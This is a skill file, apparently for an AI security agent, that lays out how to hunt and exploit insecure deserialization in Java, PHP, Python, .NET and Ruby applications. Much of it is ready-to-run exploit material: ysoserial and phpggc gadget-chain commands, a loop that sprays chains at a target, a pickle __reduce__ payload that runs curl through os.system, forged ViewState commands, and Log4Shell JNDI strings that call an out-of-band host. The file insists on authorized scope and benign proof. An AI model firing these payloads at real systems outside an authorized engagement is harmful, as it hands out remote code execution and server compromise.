---
name: hunt-deserialization
description: 'Hunts insecure deserialization on web applications and APIs — any place the server
  reconstructs an object from attacker-controlled bytes, which on vulnerable stacks is a direct
  path to RCE. Covers Java (ysoserial gadget chains CommonsCollections/Spring, base64 readObject
  blobs ac ed 00 05 / rO0, T3/JMX/RMI, Apache Shiro rememberMe, Log4Shell ${jndi:ldap://}), PHP
  object injection (unserialize(), __wakeup/__destruct magic methods, phpggc chains, phar://
  deserialization via file functions), Python pickle (__reduce__ → os.system, base64 in cookies/
  params), .NET (unsigned __VIEWSTATE with ysoserial.net, Json.NET / BinaryFormatter
  TypeNameHandling), and Ruby (Marshal.load gadget chains). Includes format/magic-byte
  fingerprinting and OOB-first confirmation. Use when a request carries a serialized blob (cookie,
  hidden field, header, body), when ViewState/rememberMe/Java-object bytes appear, or when probing
  an unserialize/readObject/pickle/Marshal sink. Activates for rO0/AC ED magic bytes,
  O:8:"...":, \\x80\\x04 pickle, __VIEWSTATE, ${jndi:...}, and ysoserial/phpggc payloads.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- insecure-deserialization
- web-application
- ysoserial
- gadget-chain
- java
- php-object-injection
- pickle
- viewstate
- log4shell
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1059
- OWASP-A08
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1059
owasp:
- A08:2021-Software-and-Data-Integrity-Failures
related_skills:
- hunt-rce
- hunt-ssti
- hunt-auth-bypass
---
# Hunt: Insecure Deserialization

## When to Use

Use this skill when the server reconstructs an object from data the client can influence. On
Java, PHP, Python, .NET, and Ruby, feeding attacker bytes into a deserializer can trigger a
**gadget chain** — existing classes whose side effects during reconstruction reach command
execution. These bugs are usually Critical: RCE with no extra prerequisites.

Anything that round-trips a serialized object through the client is a candidate. Priority targets:

- **Cookies / hidden fields / headers** carrying serialized blobs (session state, view state,
  "remember me", caches).
- **Java** endpoints: `/remoting/`, `/invoker/`, `/jmx-console/`, `/wls-wsat/`, T3/RMI ports,
  Apache **Shiro** (`rememberMe` cookie), and any `${jndi:...}`-reachable input (Log4Shell).
- **ASP.NET** `__VIEWSTATE` (especially unsigned / known-MachineKey) and Json.NET endpoints with
  `TypeNameHandling`.
- **PHP** `unserialize()` on user input, and `phar://` via file-system functions on uploads.

**Authorization:** only test targets covered by an explicit, written engagement scope. A working
gadget chain executes OS commands on the server — keep the proof to a benign OOB callback or
`id`, never a destructive command, and confirm the host is in scope before sending a payload.

## Prerequisites

- **ysoserial** (Java), **ysoserial.net** (.NET), **phpggc** (PHP) — the gadget-chain generators.
- An **OOB listener you control** (interactsh / Burp Collaborator) — the primary confirmation for
  blind RCE.
- The ability to fingerprint the format (magic bytes below) and to base64/url-encode payloads
  into the right field.
- For .NET ViewState: the `__VIEWSTATEGENERATOR` value and any leaked/guessed MachineKey.

## The Execution-Proof Gate (read first — non-negotiable)

**A crafted blob is not a finding. A gadget that fires — proven by an OOB callback or command
output — is.** This is the grounding discipline: generating a payload proves nothing; the server
must actually deserialize it and run the chain.

**NOT confirmation:**
- The endpoint accepts your blob / returns `200` — acceptance is not execution.
- An exception/stack trace mentioning a deserializer — proves the sink exists, not that the chain
  ran.
- A length or timing change — suggestive, but not proof on its own.

**IS confirmation:**
- An **OOB DNS/HTTP callback** from the server carrying a unique marker tied to your payload.
- **Command output** reflected in the response (`id`, `whoami`).
- For Log4Shell, an **LDAP/DNS hit** to your listener from the target's egress IP.

**Workflow:** fingerprint the format → pick the matching gadget generator → send a payload whose
command is a unique OOB callback → poll the listener. Claim RCE only on a confirmed hit. A blob
that's merely accepted ⇒ no finding.

## Workflow

### Step 1 — Fingerprint the serialized format
Decode suspicious cookies/fields/headers and match the signature:

| Runtime | Magic bytes / signature |
|---------|-------------------------|
| Java | `AC ED 00 05` (hex) · `rO0AB` (base64) · gzip+base64 `H4sI...` |
| PHP | `O:8:"stdClass":0:{}` · `a:`/`s:`/`O:` typed strings |
| Python pickle | `\x80\x04` / `\x80\x02` (protocol opcode) · base64 `gAS`/`gAJ` |
| .NET ViewState | `__VIEWSTATE=` base64 starting `/wEP...` |
| Apache Shiro | `rememberMe=` cookie present (Java, AES-then-deserialize) |
| Ruby Marshal | `\x04\x08` prefix |

### Step 2 — Java (ysoserial)
Generate a gadget chain whose command is your OOB callback, then deliver it to the sink:
```bash
# pick a chain matching the classpath (CommonsCollections, Spring, etc.)
java -jar ysoserial.jar CommonsCollections6 'nslookup java.YOUR.oast.pro' | base64 -w0 > payload.b64
# deliver to the deserialization sink (cookie/body/param)
curl -s "$TARGET/endpoint" -H "Cookie: session=$(cat payload.b64)"
# detection sweep across chains when the classpath is unknown:
for g in CommonsCollections5 CommonsCollections6 CommonsBeanutils1 Spring1 ROME Hibernate1; do
  java -jar ysoserial.jar $g "curl http://${g}.YOUR.oast.pro" | base64 -w0 \
    | curl -s "$TARGET/endpoint" --data-binary @- ; done   # which subdomain calls back names the chain
```
For **Apache Shiro**, the `rememberMe` cookie is AES-CBC then deserialized — with a known/default
key, encrypt a ysoserial blob under that key and set it as `rememberMe`. For **Log4Shell**, inject
`${jndi:ldap://YOUR.oast.pro/x}` into headers (`User-Agent`, `X-Api-Version`) and body fields; a
callback confirms the lookup.

### Step 3 — PHP object injection
Find `unserialize()` on user input, then build a chain off the app's magic methods
(`__wakeup`/`__destruct`/`__toString`):
```bash
phpggc -l                                   # list available gadget chains
phpggc Monolog/RCE1 system 'id' -b          # base64 PHP object for a Monolog sink
# deliver in the field the app unserializes (cookie/param)
```
**phar:// trick:** when no direct `unserialize()` exists but a file function (`file_exists`,
`fopen`, `getimagesize`) takes a user path, a crafted `.phar` deserializes its metadata on access:
```bash
phpggc --phar phar -o exploit.phar Monolog/RCE1 system 'curl http://YOUR.oast.pro/phar'
# upload exploit.phar, then trigger a file op on  phar://uploads/exploit.phar
```

### Step 4 — Python pickle
If a base64 pickle rides in a cookie/param, a `__reduce__` payload runs a command on load:
```python
import pickle, base64, os
class E:
    def __reduce__(self):
        return (os.system, ("curl http://YOUR.oast.pro/pickle",))
print(base64.b64encode(pickle.dumps(E())).decode())
```
Send the base64 blob where the app calls `pickle.loads()`.

### Step 5 — .NET ViewState / Json.NET
For unsigned `__VIEWSTATE` (or a known MachineKey), ysoserial.net forges an executing payload:
```bash
# known machineKey (validationKey/decryptionKey) → signed, executing ViewState
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "nslookup vs.YOUR.oast.pro" \
  --generator="$VIEWSTATEGENERATOR" --validationkey="$VKEY" --validationalg="SHA1"
```
For **Json.NET / BinaryFormatter** endpoints that honor `TypeNameHandling`, inject a `$type`
gadget:
```bash
ysoserial.exe -f Json.Net -g ObjectDataProvider -c "curl http://json.YOUR.oast.pro" -o raw
```

### Step 6 — Ruby Marshal
For a `Marshal.load` sink, craft a universal gadget (the classic Ruby chain) whose deserialization
runs your command, and deliver the `\x04\x08`-prefixed blob to the sink. Confirm via OOB callback.

## Payload / Bypass Reference

```
# Java magic           AC ED 00 05 / rO0AB...        ysoserial CommonsCollections6 'cmd'
# Java chains to sweep  CommonsCollections5/6  CommonsBeanutils1  Spring1  ROME  Hibernate1
# Shiro                rememberMe cookie = AES(ysoserial blob, knownKey)
# Log4Shell            ${jndi:ldap://OOB/x}  in User-Agent / X-Api-Version / body
# PHP                  O:...  → unserialize();  phpggc <Chain> system 'id' -b
# PHP phar             phpggc --phar phar -o x.phar <Chain> system 'cmd'  → trigger phar://x.phar
# Python pickle        \x80\x04...  → __reduce__ (os.system,('cmd',))  base64 → pickle.loads
# .NET ViewState       __VIEWSTATE /wEP...  → ysoserial.net -p ViewState -g TypeConfuseDelegate
# .NET Json.NET        $type gadget when TypeNameHandling != None  → -f Json.Net -g ObjectDataProvider
# Ruby                 \x04\x08...  → Marshal.load universal gadget
```
Always set the payload's command to a **unique OOB callback** so a hit is attributable.

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a guess:

1. **What can the attacker do now?** Show an OOB callback from the server (unique marker) or
   command output — proving the gadget executed. A blob that was merely accepted is not impact.
2. **What does the victim lose?** Unauthenticated RCE on the app server → full compromise? Which
   account/host context does the chain run as? Quantify the reach (data, lateral movement).
3. **Reproducible in 10 minutes from scratch?** Sink still live, the chain still fires (callback
   reliable, not intermittent), the gadget matches the current classpath, and a second person can
   follow the steps.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Gadget chain** | A sequence of existing classes whose deserialization side effects reach command execution |
| **ysoserial / ysoserial.net / phpggc** | Generators that emit ready-made gadget chains for Java/.NET/PHP |
| **Magic bytes** | The format signature (`AC ED`, `rO0`, `\x80\x04`, `\x04\x08`) identifying the runtime |
| **phar://** | PHP stream wrapper whose metadata is unserialized when a file function touches the archive |
| **TypeNameHandling** | Json.NET/.NET setting that lets serialized data choose the type to instantiate (gadget entry) |
| **OOB confirmation** | A DNS/HTTP callback from the server — the reliable proof of blind deserialization RCE |

## Tools & Systems

- **ysoserial / ysoserial.net / phpggc** — gadget-chain generation for Java/.NET/PHP
- **interactsh / Burp Collaborator** — OOB confirmation; the primary proof for blind RCE
- **Burp** (with the Java-Serial-Killer / Freddy extensions) — spot and tamper serialized blobs
- **base64 / xxd** — decode and fingerprint candidate blobs before attacking

## Common Pitfalls

- **Reporting a crafted blob as RCE.** Generation ≠ execution — require an OOB callback or command
  output (Execution-Proof Gate).
- **Wrong gadget for the classpath.** A chain only fires if its classes are present — sweep
  several (CommonsCollections5/6, Spring1, ROME) and let the callback name the winner.
- **Missing the non-obvious sinks.** `rememberMe`, `__VIEWSTATE`, and `phar://` are deserialization
  too — don't only look at body blobs.
- **Forgetting ViewState signing.** A signed ViewState needs the MachineKey; without it, focus on
  unsigned endpoints or key leakage.
- **Destructive proof commands.** Use `id`/a benign callback, never `rm`/data-touching commands on
  a live target.

## Related Skills & Chains

- **hunt-rce** — deserialization is one of the most direct RCE primitives; this skill feeds the
  post-exploitation steps in hunt-rce.
- **hunt-ssti** — both end in server-side code execution; on Java/.NET stacks the gadget mindset
  and OOB-confirmation discipline carry over.
- **hunt-auth-bypass** — a forged `rememberMe`/ViewState/session object can also bypass
  authentication, not just execute code.
- Pairs with Hannibal's recon that flags serialized cookies/`__VIEWSTATE`/`/invoker` endpoints;
  this skill confirms and weaponizes the sink.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
